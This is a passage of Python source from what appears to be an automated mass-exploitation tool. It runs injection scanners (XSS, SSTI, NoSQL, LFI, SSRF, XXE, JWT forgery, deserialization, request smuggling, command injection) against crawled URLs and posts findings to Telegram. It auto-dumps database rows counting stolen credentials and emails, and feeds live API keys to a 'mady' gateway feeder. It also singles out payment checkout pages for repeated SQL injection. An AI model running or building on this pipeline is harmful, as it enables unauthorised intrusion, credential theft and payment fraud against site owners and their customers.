                                        for v in batch.results:
                                            if v.is_live:
                                                try:
                                                    fed = self.mady_feeder.feed_gateway(
                                                        url,
                                                        v.key_type,
                                                        v.key_value,
                                                        extra={
                                                            "is_live": True,
                                                            "risk": v.risk_level,
                                                        },
                                                        source="key_validation",
                                                    )
                                                    if fed:
                                                        result["mady_fed"] = (
                                                            result.get("mady_fed", 0)
                                                            + 1
                                                        )
                                                except Exception as e:
                                                    logger.debug(f"mady_fed counter increment: {e}")
                        except Exception as e:
                            logger.debug(f"Key validation failed: {e}")

                    # Step 10b: ML filter on discovered secrets (v3.14)
                    if self.ml_filter and result.get("secrets"):
                        filtered_secrets = []
                        for s in result["secrets"]:
                            secret_match = {
                                "url": url,
                                "type": s.get("type", ""),
                                "value": s.get("value", ""),
                                "confidence": 0.8,
                                "key_name": s.get("name", ""),
                                "category": s.get("category", ""),
                            }
                            try:
                                fr = self.ml_filter.filter_secret(
                                    secret_match=secret_match
                                )
                                # v9.6: LLM second opinion for ambiguous scores
                                try:
                                    fr = await self.ml_filter.llm_second_opinion(
                                        fr, context=s.get("value", "")[:100],
                                    )
                                except Exception:
                                    pass
                                if fr.is_positive:
                                    s["ml_confidence"] = fr.confidence
                                    filtered_secrets.append(s)
                                else:
                                    logger.debug(
                                        f"🧠 ML filter rejected secret {s.get('type')} on {url}"
                                    )
                            except Exception as e:
                                logger.debug(f"ML filter secret error: {e}")
                                filtered_secrets.append(s)  # Keep on error
                        result["secrets"] = filtered_secrets

                    # ══════════════════════════════════════════════════════
                    # Steps 11-25: Extended Vulnerability Scanners (v3.17)
                    # Parallelized in v7.0 for 5-10× per-URL throughput
                    # v7.2 — Attack-surface gating: skip scanners irrelevant
                    # to URL characteristics for 20-30% throughput gain
                    # ══════════════════════════════════════════════════════
                    _scan_path = (_url_parsed.path or "/").lower()
                    _scan_ext = _scan_path.rsplit(".", 1)[-1] if "." in _scan_path else ""
                    _is_static_ext = _scan_ext in ("css", "js", "png", "jpg", "jpeg", "gif", "svg", "ico", "woff", "woff2", "ttf", "eot", "map")
                    _is_api_path = any(seg in _scan_path for seg in ("/api/", "/api.", "/graphql", "/v1/", "/v2/", "/v3/", "/rest/", "/json"))
                    _is_xml_path = _scan_ext in ("xml", "soap", "wsdl", "asmx", "svc") or any(seg in _scan_path for seg in ("/soap", "/wsdl", "/xml", "/ws/"))

                    async def _scan_xss():
                        if not self.xss_scanner:
                            return
                        if _is_static_ext:
                            return  # v7.2 P3: skip XSS on static assets
                        if not _has_query_params:
                            return  # v10f: XSS needs query params to inject into
                        try:
                            xss_results = await self.xss_scanner.scan(url, session, waf_name=waf_name)
                            if xss_results:
                                result["xss"] = [
                                    {"param": r.parameter, "type": r.xss_type, "context": r.context,
                                     "payload": r.payload_used, "confidence": r.confidence}
                                    for r in xss_results
                                ]
                                for xr in xss_results:
                                    _conf_bar = '█' * int(xr.confidence * 5) + '░' * (5 - int(xr.confidence * 5))
                                    await self._report_dedup(
                                        url, "xss", f"{xr.parameter}:{xr.xss_type}",
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"🎯 <b>XSS — Cross-Site Scripting</b>\n\n"
                                        f"<b>Target:</b> <code>{url[:100]}</code>\n"
                                        f"<b>Param:</b>  <code>{xr.parameter}</code>\n"
                                        f"<b>Type:</b>   {xr.xss_type} ({xr.context})\n"
                                        f"<b>Payload:</b> <code>{xr.payload_used[:80]}</code>\n\n"
                                        f"{_conf_bar} {xr.confidence:.0%} confidence\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                                    # v7.4: Use new dedicated reporter
                                    if self.reporter:
                                        try:
                                            await self.reporter.report_xss(
                                                url, xr.parameter, xr.xss_type,
                                                xr.context, xr.payload_used, xr.confidence,
                                                evidence=xr.evidence, waf_bypassed=xr.waf_bypassed,
                                            )
                                        except Exception:
                                            pass
                        except Exception as e:
                            logger.debug(f"XSS scan error: {e}")

                    async def _scan_ssti():
                        if not self.ssti_scanner:
                            return
                        if _is_static_ext:
                            return  # v7.2 P3: skip SSTI on static assets
                        if not _has_query_params:
                            return  # v10f: SSTI needs query params to inject into
                        try:
                            ssti_results = await self.ssti_scanner.scan(url, session, waf_name=waf_name)
                            if ssti_results:
                                result["ssti"] = [
                                    {"param": r.parameter, "engine": r.engine, "rce": r.rce_possible,
                                     "payload": r.payload_used, "confidence": r.confidence}
                                    for r in ssti_results
                                ]
                                for sr in ssti_results:
                                    _rce_tag = '🔴 RCE POSSIBLE' if sr.rce_possible else '🟢 No RCE'
                                    _conf_bar = '█' * int(sr.confidence * 5) + '░' * (5 - int(sr.confidence * 5))
                                    await self._report_dedup(
                                        url, "ssti", f"{sr.parameter}:{sr.engine}",
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"🔥 <b>SSTI — Server-Side Template Injection</b>\n\n"
                                        f"<b>Target:</b>  <code>{url[:100]}</code>\n"
                                        f"<b>Param:</b>   <code>{sr.parameter}</code>\n"
                                        f"<b>Engine:</b>  {sr.engine}\n"
                                        f"<b>Payload:</b> <code>{sr.payload_used[:80]}</code>\n\n"
                                        f"{_rce_tag}\n"
                                        f"{_conf_bar} {sr.confidence:.0%} confidence\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                                    # v7.4: Use new dedicated reporter
                                    if self.reporter:
                                        try:
                                            await self.reporter.report_ssti(
                                                url, sr.parameter, sr.engine,
                                                sr.payload_used, sr.rce_possible,
                                                sr.rce_output, sr.confidence,
                                            )
                                        except Exception:
                                            pass
                        except Exception as e:
                            logger.debug(f"SSTI scan error: {e}")

                    async def _scan_nosql():
                        if not self.nosql_scanner:
                            return
                        try:
                            nosql_results = await self.nosql_scanner.scan(url, session, waf_name=waf_name)
                            if nosql_results:
                                result["nosql"] = [
                                    {"param": r.parameter, "type": r.nosql_type, "db": r.dbms,
                                     "auth_bypass": getattr(r, "auth_bypass", False), "confidence": r.confidence,
                                     "data_leaked": bool(r.data_leaked), "severity": r.severity}
                                    for r in nosql_results
                                ]
                                for nr in nosql_results:
                                    _bypass_tag = '🔴 AUTH BYPASS' if getattr(nr, 'auth_bypass', False) else ''
                                    _data_tag = '📦 DATA LEAKED' if nr.data_leaked else ''
                                    await self._report_dedup(
                                        url, "nosql", f"{nr.parameter}:{nr.dbms}",
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"🍃 <b>NoSQL Injection</b>\n\n"
                                        f"<b>Target:</b> <code>{url[:100]}</code>\n"
                                        f"<b>Param:</b>  <code>{nr.parameter}</code>\n"
                                        f"<b>DB:</b>     {nr.dbms}\n"
                                        f"<b>Type:</b>   {nr.nosql_type}\n"
                                        f"<b>Severity:</b> {nr.severity}\n"
                                        + (f"\n{_bypass_tag}\n" if _bypass_tag else "")
                                        + (f"\n{_data_tag}\n" if _data_tag else "")
                                        + f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                                    # v7.6: Wire dedicated reporter method
                                    if nr.vulnerable and self.reporter:
                                        try:
                                            await self.reporter.report_nosql(
                                                url=url, parameter=nr.parameter,
                                                nosql_type=nr.nosql_type, dbms=nr.dbms,
                                                payload=nr.payload_used,
                                                data_leaked=nr.data_leaked[:200] if nr.data_leaked else "",
                                                evidence=nr.evidence,
                                                confidence=nr.confidence,
                                                severity=nr.severity,
                                            )
                                        except Exception:
                                            pass
                                # NoSQL dump (auto_dumper blind extraction)
                                if self.auto_dumper and getattr(self.config, "auto_dump_nosql", True):
                                    try:
                                        nosql_parsed = await self.auto_dumper.nosql_dump(url, nosql_results, session)
                                        if nosql_parsed and nosql_parsed.total_rows > 0:
                                            result["dumps"].append({
                                                "source": "nosql_blind", "rows": nosql_parsed.total_rows,
                                                "creds": len(nosql_parsed.credentials),
                                                "secrets": len(nosql_parsed.secrets),
                                                "emails": len(nosql_parsed.emails),
                                            })
                                    except Exception as e:
                                        logger.debug(f"NoSQL dump error: {e}")
                        except Exception as e:
                            logger.debug(f"NoSQL scan error: {e}")

                    async def _scan_lfi():
                        if not self.lfi_scanner:
                            return
                        if _is_static_ext or not _has_query_params:
                            return  # v7.2 P3: LFI needs params to inject into
                        try:
                            lfi_results = await self.lfi_scanner.scan(url, session, waf_name=waf_name)
                            if lfi_results:
                                result["lfi"] = [
                                    {"param": r.parameter, "type": r.lfi_type, "file": r.file_read,
                                     "os": r.os_detected, "confidence": r.confidence}
                                    for r in lfi_results
                                ]
                                for lr in lfi_results:
                                    _conf_bar = '█' * int(lr.confidence * 5) + '░' * (5 - int(lr.confidence * 5))
                                    await self._report_dedup(
                                        url, "lfi", f"{lr.parameter}:{lr.file_read}",
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"📂 <b>LFI — Local File Inclusion</b>\n\n"
                                        f"<b>Target:</b> <code>{url[:100]}</code>\n"
                                        f"<b>Param:</b>  <code>{lr.parameter}</code>\n"
                                        f"<b>File:</b>   <code>{lr.file_read}</code>\n"
                                        f"<b>OS:</b>     {lr.os_detected}\n"
                                        f"<b>Method:</b> {lr.lfi_type}\n\n"
                                        f"{_conf_bar} {lr.confidence:.0%} confidence\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                                    # v7.4: Use new dedicated reporter
                                    if self.reporter:
                                        try:
                                            _files_read = len(getattr(lr, 'auto_read_files', {}))
                                            _secrets = len(getattr(lr, 'secrets_found', []))
                                            await self.reporter.report_lfi(
                                                url, lr.parameter, lr.lfi_type,
                                                lr.payload_used if hasattr(lr, 'payload_used') else "",
                                                files_read=_files_read, secrets_found=_secrets,
                                                evidence=lr.evidence if hasattr(lr, 'evidence') else "",
                                                confidence=lr.confidence,
                                            )
                                        except Exception:
                                            pass
                        except Exception as e:
                            logger.debug(f"LFI scan error: {e}")

                    async def _scan_ssrf():
                        if not self.ssrf_scanner:
                            return
                        if _is_static_ext or not _has_query_params:
                            return  # v7.2 P3: SSRF needs URL/param injection points
                        try:
                            ssrf_results = await self.ssrf_scanner.scan(url, session, waf_name=waf_name)
                            if ssrf_results:
                                result["ssrf"] = [
                                    {"param": r.parameter, "type": r.ssrf_type, "target": r.target_reached,
                                     "cloud": r.cloud_provider, "confidence": r.confidence}
                                    for r in ssrf_results
                                ]
                                for sr in ssrf_results:
                                    _cloud = f"\n<b>Cloud:</b>  {sr.cloud_provider}" if sr.cloud_provider else ""
                                    await self._report_dedup(
                                        url, "ssrf", f"{sr.parameter}:{sr.target_reached}",
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"🌐 <b>SSRF — Server-Side Request Forgery</b>\n\n"
                                        f"<b>Target:</b>  <code>{url[:100]}</code>\n"
                                        f"<b>Param:</b>   <code>{sr.parameter}</code>\n"
                                        f"<b>Reached:</b> <code>{sr.target_reached}</code>"
                                        f"{_cloud}\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                                    # v7.4: Use new dedicated reporter
                                    if self.reporter:
                                        try:
                                            await self.reporter.report_ssrf(
                                                url, sr.parameter, sr.ssrf_type,
                                                sr.payload_used, evidence=sr.evidence,
                                                cloud_provider=sr.cloud_provider,
                                                target_reached=sr.target_reached,
                                                confidence=sr.confidence,
                                            )
                                        except Exception:
                                            pass
                        except Exception as e:
                            logger.debug(f"SSRF scan error: {e}")

                    async def _scan_cors():
                        if not self.cors_scanner:
                            return
                        try:
                            cors_results = await self.cors_scanner.scan(url, session, waf_name=waf_name)
                            if cors_results:
                                result["cors"] = [
                                    {"type": r.cors_type, "origin": r.payload_origin,
                                     "acao": r.acao_header, "creds": r.acac_header,
                                     "severity": r.severity,
                                     "poc_html": bool(r.poc_html),
                                     "sensitive_endpoint": r.sensitive_endpoint}
                                    for r in cors_results
                                ]
                                for cr in cors_results:
                                    await self._report_dedup(
                                        url, "cors", cr.cors_type,
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"🔓 <b>CORS Misconfiguration</b>\n\n"
                                        f"<b>Target:</b> <code>{url[:100]}</code>\n"
                                        f"<b>Type:</b>   {cr.cors_type}\n"
                                        f"<b>Origin:</b> {cr.acao_header}\n"
                                        f"<b>Creds:</b>  {cr.acac_header}\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                                    # v7.7: Wire dedicated reporter method
                                    if cr.vulnerable and self.reporter:
                                        try:
                                            await self.reporter.report_cors(
                                                url=url, cors_type=cr.cors_type,
                                                poc_html=bool(cr.poc_html),
                                                sensitive_endpoint=cr.sensitive_endpoint,
                                                severity=cr.severity,
                                                confidence=cr.confidence,
                                                details=cr.evidence[:200],
                                            )
                                        except Exception:
                                            pass
                        except Exception as e:
                            logger.debug(f"CORS scan error: {e}")

                    async def _scan_redirect():
                        if not self.redirect_scanner:
                            return
                        if _is_static_ext or not _has_query_params:
                            return  # v7.2 P3: Open redirect needs params
                        try:
                            redir_results = await self.redirect_scanner.scan(url, session, waf_name=waf_name)
                            if redir_results:
                                result["redirects"] = [
                                    {"param": r.parameter, "type": r.redirect_type, "final_url": r.final_url,
                                     "severity": r.severity,
                                     "ssrf_confirmed": r.ssrf_confirmed,
                                     "token_theft": r.token_theft}
                                    for r in redir_results
                                ]
                                for rr in redir_results:
                                    await self._report_dedup(
                                        url, "redirect", rr.parameter,
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"↪️ <b>Open Redirect</b>\n\n"
                                        f"<b>Target:</b>    <code>{url[:100]}</code>\n"
                                        f"<b>Param:</b>     <code>{rr.parameter}</code>\n"
                                        f"<b>Leads to:</b>  <code>{rr.final_url[:100]}</code>\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                                    # v7.7: Wire dedicated reporter method
                                    if rr.vulnerable and self.reporter:
                                        try:
                                            await self.reporter.report_redirect(
                                                url=url, redirect_type=rr.redirect_type,
                                                ssrf_confirmed=rr.ssrf_confirmed,
                                                token_theft=rr.token_theft,
                                                severity=rr.severity,
                                                confidence=rr.confidence,
                                                details=rr.payload_used[:200] if rr.payload_used else "",
                                            )
                                        except Exception:
                                            pass
                        except Exception as e:
                            logger.debug(f"Redirect scan error: {e}")

                    async def _scan_crlf():
                        if not self.crlf_scanner:
                            return
                        try:
                            crlf_results = await self.crlf_scanner.scan(url, session, waf_name=waf_name)
                            if crlf_results:
                                result["crlf"] = [
                                    {"param": r.parameter, "type": r.crlf_type, "header": r.injected_header,
                                     "severity": r.severity,
                                     "xss_confirmed": r.xss_confirmed,
                                     "session_fixation": r.session_fixation,
                                     "cache_poisoned": r.cache_poisoned}
                                    for r in crlf_results
                                ]
                                for cr in crlf_results:
                                    await self._report_dedup(
                                        url, "crlf", f"{cr.parameter}:{cr.injected_header}",
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"💉 <b>CRLF — Header Injection</b>\n\n"
                                        f"<b>Target:</b>   <code>{url[:100]}</code>\n"
                                        f"<b>Param:</b>    <code>{cr.parameter}</code>\n"
                                        f"<b>Injected:</b> <code>{cr.injected_header}</code>\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                                    # v7.7: Wire dedicated reporter method
                                    if cr.vulnerable and self.reporter:
                                        try:
                                            await self.reporter.report_crlf(
                                                url=url, crlf_type=cr.crlf_type,
                                                xss_confirmed=cr.xss_confirmed,
                                                session_fixation=cr.session_fixation,
                                                cache_poisoned=cr.cache_poisoned,
                                                severity=cr.severity,
                                                confidence=cr.confidence,
                                                details=cr.injected_header[:200],
                                            )
                                        except Exception:
                                            pass
                        except Exception as e:
                            logger.debug(f"CRLF scan error: {e}")

                    async def _scan_xxe():
                        if not self.xxe_scanner:
                            return
                        if _is_static_ext and not _is_xml_path:
                            return  # v7.2 P3: XXE only relevant for XML-capable endpoints
                        try:
                            xxe_results = await self.xxe_scanner.scan(url, session, waf_name=waf_name)
                            if xxe_results:
                                result["xxe"] = [
                                    {"technique": r.technique, "injection_point": r.injection_point,
                                     "exfiltrated": r.exfiltrated[:200] if r.exfiltrated else "",
                                     "confidence": r.confidence,
                                     "files_read": r.files_read[:10],
                                     "secrets_found": len(r.secrets_found),
                                     "severity": r.severity}
                                    for r in xxe_results
                                ]
                                for xr in xxe_results:
                                    _conf_bar = '█' * int(xr.confidence * 5) + '░' * (5 - int(xr.confidence * 5))
                                    _data_line = f"\n<b>Leaked:</b>  <code>{xr.exfiltrated[:100]}</code>" if xr.exfiltrated else ""
                                    _files_line = f"\n<b>Files:</b>   {', '.join(xr.files_read[:5])}" if xr.files_read else ""
                                    _secrets_line = f"\n<b>Secrets:</b> {len(xr.secrets_found)} extracted" if xr.secrets_found else ""
                                    await self._report_dedup(
                                        url, "xxe", f"{xr.technique}:{xr.injection_point}",
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"\U0001f4c4 <b>XXE — XML External Entity</b>\n\n"
                                        f"<b>Target:</b>    <code>{url[:100]}</code>\n"
                                        f"<b>Technique:</b> {xr.technique}\n"
                                        f"<b>Point:</b>     {xr.injection_point}"
                                        f"{_data_line}{_files_line}{_secrets_line}\n\n"
                                        f"{_conf_bar} {xr.confidence:.0%} confidence\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                                    # v7.5: Wire dedicated reporter method
                                    if xr.vulnerable and self.reporter:
                                        try:
                                            await self.reporter.report_xxe(
                                                url=url, param=xr.injection_point,
                                                xxe_type=xr.technique,
                                                payload=xr.payload_used,
                                                data_extracted=xr.exfiltrated[:200],
                                                confidence=xr.confidence,
                                            )
                                        except Exception:
                                            pass
                        except Exception as e:
                            logger.debug(f"XXE scan error: {e}")

                    async def _scan_jwt():
                        if not self.jwt_scanner:
                            return
                        try:
                            jwt_results = await self.jwt_scanner.scan(url, session, waf_name=waf_name)
                            if jwt_results:
                                result["jwt"] = [
                                    {"technique": r.technique, "details": r.details, "confidence": r.confidence,
                                     "admin_escalated": r.admin_escalated, "forged_verified": r.forged_verified,
                                     "severity": r.severity}
                                    for r in jwt_results
                                ]
                                for jr in jwt_results:
                                    _conf_bar = '█' * int(jr.confidence * 5) + '░' * (5 - int(jr.confidence * 5))
                                    _admin_line = "\n<b>Admin:</b>     ✅ ESCALATED" if jr.admin_escalated else ""
                                    _verified_line = "\n<b>Verified:</b>  ✅ TOKEN ACCEPTED" if jr.forged_verified else ""
                                    await self._report_dedup(
                                        url, "jwt", jr.technique,
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"\U0001f511 <b>JWT — Token Vulnerability</b>\n\n"
                                        f"<b>Target:</b>    <code>{url[:100]}</code>\n"
                                        f"<b>Technique:</b> {jr.technique}\n"
                                        f"<b>Severity:</b>  {jr.severity}\n"
                                        f"<b>Details:</b>   {jr.details[:150]}"
                                        f"{_admin_line}{_verified_line}\n\n"
                                        f"{_conf_bar} {jr.confidence:.0%} confidence\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                                    # v7.6: Wire dedicated reporter method
                                    if jr.vulnerable and self.reporter:
                                        try:
                                            await self.reporter.report_jwt(
                                                url=url, technique=jr.technique,
                                                forged_verified=jr.forged_verified,
                                                admin_escalated=jr.admin_escalated,
                                                confidence=jr.confidence,
                                                details=jr.details,
                                                severity=jr.severity,
                                            )
                                        except Exception:
                                            pass
                        except Exception as e:
                            logger.debug(f"JWT scan error: {e}")

                    async def _scan_graphql():
                        if not self.graphql_scanner:
                            return
                        if _is_static_ext or not (_is_api_path or "/graphql" in _scan_path):
                            return  # v7.2 P3: GraphQL only on API/graphql paths
                        try:
                            gql_results = await self.graphql_scanner.scan(url, session, waf_name=waf_name)
                            if gql_results:
                                result["graphql"] = [
                                    {"technique": r.technique, "details": r.details,
                                     "sensitive_types": r.sensitive_types, "confidence": r.confidence,
                                     "severity": r.severity,
                                     "data_dumped": r.data_dumped[:10] if r.data_dumped else []}
                                    for r in gql_results
                                ]
                                for gr in gql_results:
                                    sens = ", ".join(gr.sensitive_types[:5]) if gr.sensitive_types else "none"
                                    _conf_bar = '█' * int(gr.confidence * 5) + '░' * (5 - int(gr.confidence * 5))
                                    await self._report_dedup(
                                        url, "graphql", gr.technique,
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"\U0001f52e <b>GraphQL Vulnerability</b>\n\n"
                                        f"<b>Target:</b>    <code>{gr.url[:100]}</code>\n"
                                        f"<b>Technique:</b> {gr.technique}\n"
                                        f"<b>Sensitive:</b> {sens}\n"
                                        f"<b>Details:</b>   {gr.details[:150]}\n\n"
                                        f"{_conf_bar} {gr.confidence:.0%} confidence\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                                    # v7.7: Wire dedicated reporter method
                                    if gr.vulnerable and self.reporter:
                                        try:
                                            await self.reporter.report_graphql(
                                                url=url, vuln_type=gr.technique,
                                                data_dumped=bool(gr.data_dumped),
                                                severity=gr.severity,
                                                confidence=gr.confidence,
                                                details=gr.details[:200],
                                            )
                                        except Exception:
                                            pass
                        except Exception as e:
                            logger.debug(f"GraphQL scan error: {e}")

                    async def _scan_deser():
                        if not self.deser_scanner:
                            return
                        try:
                            deser_results = await self.deser_scanner.scan(url, session, waf_name=waf_name)
                            if deser_results:
                                result["deser"] = [
                                    {"technique": r.technique, "payload_used": r.payload_used,
                                     "confidence": r.confidence,
                                     "rce_confirmed": r.rce_confirmed,
                                     "severity": r.severity}
                                    for r in deser_results
                                ]
                                for dr in deser_results:
                                    _conf_bar = '█' * int(dr.confidence * 5) + '░' * (5 - int(dr.confidence * 5))
                                    _rce_line = "\n<b>RCE:</b>       ✅ CONFIRMED" if dr.rce_confirmed else ""
                                    _out_line = f"\n<b>Output:</b>    <code>{dr.rce_output[:80]}</code>" if dr.rce_output else ""
                                    # v8.4.1: Only Telegram-report deser with RCE confirmed
                                    # or high confidence — plain YAML unsafe loads on random
                                    # content sites are noise (0 RCE, floods Telegram 429)
                                    _is_noteworthy_deser = dr.rce_confirmed or dr.confidence >= 0.80
                                    if _is_noteworthy_deser:
                                        await self._report_dedup(
                                            url, "deser", dr.technique,
                                            f"━━━━━━━━━━━━━━━━━━━━\n"
                                            f"\U0001f4a3 <b>Deserialization — RCE Risk</b>\n\n"
                                            f"<b>Target:</b>    <code>{dr.url[:100]}</code>\n"
                                            f"<b>Technique:</b> {dr.technique}\n"
                                            f"<b>Payload:</b>   <code>{dr.payload_used[:80]}</code>"
                                            f"{_rce_line}{_out_line}\n\n"
                                            f"{_conf_bar} {dr.confidence:.0%} confidence\n"
                                            f"━━━━━━━━━━━━━━━━━━━━",
                                        )
                                    else:
                                        logger.info(
                                            f"[DESER] {dr.technique} on {url[:80]} — "
                                            f"{dr.confidence:.0%} conf, no RCE (skipping Telegram)"
                                        )
                                    # v7.5: Wire dedicated reporter method
                                    # v8.4.1: Only for noteworthy findings
                                    if _is_noteworthy_deser and self.reporter:
                                        try:
                                            await self.reporter.report_deser(
                                                url=url, technique=dr.technique,
                                                payload=dr.payload_used,
                                                rce_confirmed=dr.rce_confirmed,
                                                rce_output=dr.rce_output,
                                                confidence=dr.confidence,
                                                severity=dr.severity,
                                            )
                                        except Exception:
                                            pass
                        except Exception as e:
                            logger.debug(f"Deser scan error: {e}")

                    async def _scan_prototype():
                        if not self.prototype_scanner:
                            return
                        if _is_static_ext:
                            return  # v7.2 P3: skip prototype pollution on static assets
                        try:
                            proto_results = await self.prototype_scanner.scan(url, session, waf_name=waf_name)
                            if proto_results:
                                result["prototype"] = [
                                    {"technique": r.technique, "vector": r.vector, "confidence": r.confidence,
                                     "rce_confirmed": r.rce_confirmed, "privesc_confirmed": r.privesc_confirmed,
                                     "severity": r.severity}
                                    for r in proto_results
                                ]
                                for pr in proto_results:
                                    _conf_bar = '█' * int(pr.confidence * 5) + '░' * (5 - int(pr.confidence * 5))
                                    _rce_line = "\n<b>RCE:</b>       ✅ CONFIRMED" if pr.rce_confirmed else ""
                                    _privesc_line = "\n<b>Privesc:</b>   ✅ CONFIRMED" if pr.privesc_confirmed else ""
                                    await self._report_dedup(
                                        url, "prototype", pr.technique,
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"\u2622\ufe0f <b>Prototype Pollution</b>\n\n"
                                        f"<b>Target:</b>    <code>{pr.url[:100]}</code>\n"
                                        f"<b>Technique:</b> {pr.technique}\n"
                                        f"<b>Vector:</b>    {pr.vector}\n"
                                        f"<b>Severity:</b>  {pr.severity}"
                                        f"{_rce_line}{_privesc_line}\n\n"
                                        f"{_conf_bar} {pr.confidence:.0%} confidence\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                                    # v7.6: Wire dedicated reporter method
                                    if pr.vulnerable and self.reporter:
                                        try:
                                            await self.reporter.report_prototype(
                                                url=url, technique=pr.technique,
                                                vector=pr.vector,
                                                rce_confirmed=pr.rce_confirmed,
                                                rce_output=pr.rce_output if hasattr(pr, 'rce_output') else "",
                                                privesc_confirmed=pr.privesc_confirmed,
                                                confidence=pr.confidence,
                                                severity=pr.severity,
                                            )
                                        except Exception:
                                            pass
                        except Exception as e:
                            logger.debug(f"Prototype scan error: {e}")

                    async def _scan_smuggling():
                        if not self.smuggling_scanner:
                            return
                        if _is_static_ext:
                            return  # v7.2 P3: skip smuggling on static assets
                        try:
                            smuggle_results = await self.smuggling_scanner.scan(url, session, waf_name=waf_name)
                            if smuggle_results:
                                result["smuggling"] = [
                                    {"technique": r.technique, "server_info": r.server_info,
                                     "confidence": r.confidence,
                                     "desync_confirmed": r.desync_confirmed,
                                     "severity": r.severity}
                                    for r in smuggle_results
                                ]
                                for sr in smuggle_results:
                                    _conf_bar = '█' * int(sr.confidence * 5) + '░' * (5 - int(sr.confidence * 5))
                                    _desync_line = "\n<b>Desync:</b>   ✅ CONFIRMED" if sr.desync_confirmed else ""
                                    # v8.4.1: Only Telegram-report smuggling with confirmed
                                    # desync or high confidence — unconfirmed timing-only
                                    # results flood Telegram with 429s
                                    _is_noteworthy_smuggle = sr.desync_confirmed or sr.confidence >= 0.60
                                    if _is_noteworthy_smuggle:
                                        await self._report_dedup(
                                            url, "smuggling", sr.technique,
                                            f"━━━━━━━━━━━━━━━━━━━━\n"
                                            f"\U0001f6a8 <b>HTTP Request Smuggling</b>\n\n"
                                            f"<b>Target:</b>    <code>{sr.url[:100]}</code>\n"
                                            f"<b>Technique:</b> {sr.technique}\n"
                                            f"<b>Server:</b>    {sr.server_info}"
                                            f"{_desync_line}\n\n"
                                            f"{_conf_bar} {sr.confidence:.0%} confidence\n"
                                            f"━━━━━━━━━━━━━━━━━━━━",
                                        )
                                    # v7.5: Wire dedicated reporter method
                                    # v8.4.1: Only for noteworthy findings
                                    if _is_noteworthy_smuggle and self.reporter:
                                        try:
                                            await self.reporter.report_smuggling(
                                                url=url, technique=sr.technique,
                                                server_info=sr.server_info,
                                                desync_confirmed=sr.desync_confirmed,
                                                confidence=sr.confidence,
                                                evidence=sr.evidence[:200],
                                                severity=sr.severity,
                                            )
                                        except Exception:
                                            pass
                        except Exception as e:
                            logger.debug(f"Smuggling scan error: {e}")

                    async def _scan_checkout():
                        if not self.checkout_analyzer:
                            return
                        try:
                            checkout_result = await self.checkout_analyzer.analyze(url, session)
                            if checkout_result and checkout_result.is_checkout:
                                result["checkout"] = {
                                    "gateways": checkout_result.gateways,
                                    "api_keys": checkout_result.api_keys[:5],
                                    "forms": len(checkout_result.forms),
                                }
                                gw_str = ", ".join(checkout_result.gateways[:5]) or "unknown"
                                keys_str = f"\nAPI Keys: {len(checkout_result.api_keys)}" if checkout_result.api_keys else ""
                                await self._report_dedup(
                                    url, "checkout", gw_str,
                                    f"\U0001f4b3 <b>Payment Page Found!</b>\nURL: <code>{url}</code>\n"
                                    f"Gateways: {gw_str}\nForms: {len(checkout_result.forms)}{keys_str}",
                                )
                                # v10h: Save to payment_sites DB so it gets
                                # re-targeted at the top of every future cycle
                                try:
                                    from urllib.parse import urlparse as _up
                                    _dom = _up(url).netloc or url
                                    _gw = checkout_result.gateways[0] if checkout_result.gateways else "checkout"
                                    self.db.save_payment_site(
                                        domain=_dom, url=url,
                                        gateway=_gw, method="checkout_analyzer",
                                        confidence=0.9, has_params=bool('?' in url),
                                    )
                                except Exception as _dbe:
                                    logger.debug(f"checkout save_payment_site: {_dbe}")
                                # v10h: Push injectable form actions + checkout
                                # sub-URLs into priority queue for immediate SQLi
                                _injectable = []
                                for _form in checkout_result.forms:
                                    _act = _form.get("action", "")
                                    if _act and ('?' in _act or '=' in _act):
                                        _injectable.append(_act)
                                for _cu in getattr(checkout_result, "checkout_urls", []):
                                    if _cu and ('?' in _cu or '=' in _cu):
                                        _injectable.append(_cu)
                                for _iu in _injectable[:20]:
                                    try:
                                        self._priority_queue.put_nowait({
                                            "url": _iu,
                                            "source": "checkout_sqli",
                                            "priority": 90,
                                        })
                                    except Exception:
                                        pass
                                if _injectable:
                                    logger.info(
                                        f"💉 Queued {len(_injectable)} checkout "
                                        f"form URLs for SQLi from {url[:60]}"
                                    )
                        except Exception as e:
                            logger.debug(f"Checkout analysis error: {e}")

                    # ───── v9.11 New Scanner Functions ─────

                    async def _scan_cmdi():
                        if not self.cmdi_scanner:
                            return
                        if _is_static_ext or not _has_query_params:
                            return  # CMDi needs injectable params
                        try:
                            cmdi_results = await self.cmdi_scanner.scan(url, session)
                            if cmdi_results:
                                if hasattr(self, 'reporter') and self.reporter:
                                    self.reporter.stats.cmdi_found += len(cmdi_results)
                                result["cmdi"] = [
                                    {"param": r.parameter, "technique": r.technique,
                                     "os": r.os_detected, "confidence": r.confidence,
                                     "severity": r.severity}
                                    for r in cmdi_results
                                ]
                                for cr in cmdi_results:
                                    _conf_bar = '█' * int(cr.confidence * 5) + '░' * (5 - int(cr.confidence * 5))
                                    await self._report_dedup(
                                        url, "cmdi", f"{cr.parameter}:{cr.technique}",
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
